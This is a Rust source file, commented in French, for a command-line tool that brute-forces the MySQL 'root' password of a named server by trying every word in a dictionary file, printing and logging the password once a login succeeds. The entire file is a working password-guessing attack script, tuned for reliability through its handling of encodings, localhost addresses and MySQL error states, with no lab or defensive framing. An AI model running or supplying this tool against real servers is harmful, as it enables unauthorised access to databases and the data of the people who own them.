use mysql::*;
use std::env;
use std::fs::File;
use std::io::{sink, BufRead, BufReader, Write};
use std::time::Instant;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        eprintln!("Usage: {} <serveur[:port]> <dictionnaire> [rapport]", args[0]);
        std::process::exit(1);
    }
    // 127.0.0.1 et non localhost : mysql n'essaie que la première adresse d'un nom, souvent ::1
    let url = format!("mysql://root@{}/mysql?prefer_socket=false", args[1])
        .replace("@localhost:", "@127.0.0.1:")
        .replace("@localhost/", "@127.0.0.1/");
    let server = Opts::from_url(&url).expect("Serveur invalide");
    let dictionary = BufReader::new(File::open(&args[2]).expect("Dictionnaire illisible"));
    let mut report: Box<dyn Write> = match args.get(3) {
        Some(path) => Box::new(File::create(path).expect("Rapport impossible à créer")),
        None => Box::new(sink()),
    };
    let start = Instant::now();
    for (i, line) in dictionary.split(b'\n').enumerate() {
        let line = line.expect("Dictionnaire illisible");
        let word = line.trim_ascii_end();
        // mysql n'accepte qu'un mot de passe en UTF-8 : un mot qui ne l'est pas est lu comme du Latin-1
        let password = std::str::from_utf8(word)
            .map_or_else(|_| word.iter().map(|&b| b as char).collect(), String::from);
        match Conn::new(OptsBuilder::from_opts(server.clone()).pass(Some(&password))) {
            Ok(_) => {
                println!("[+] Mot de passe trouvé: {password}");
                writeln!(report, "Mot de passe trouvé en {:.1?}: {password}", start.elapsed()).unwrap();
                return;
            }
            // 28000 : accès refusé ; toute autre erreur ne dit rien du mot de passe
            Err(Error::MySqlError(e)) if e.state == "28000" => {
                eprintln!("essai {i}: {password}");
                writeln!(report, "Refusé: {password} ({e})").unwrap();
            }
            Err(e) => {
                eprintln!("[!] Arrêt sur « {password} »: {e}");
                writeln!(report, "Arrêt sur « {password} »: {e}").unwrap();
                std::process::exit(1);
            }
        }
    }
    println!("[-] Mot de passe non trouvé");
    writeln!(report, "Mot de passe non trouvé en {:.1?}", start.elapsed()).unwrap();
}
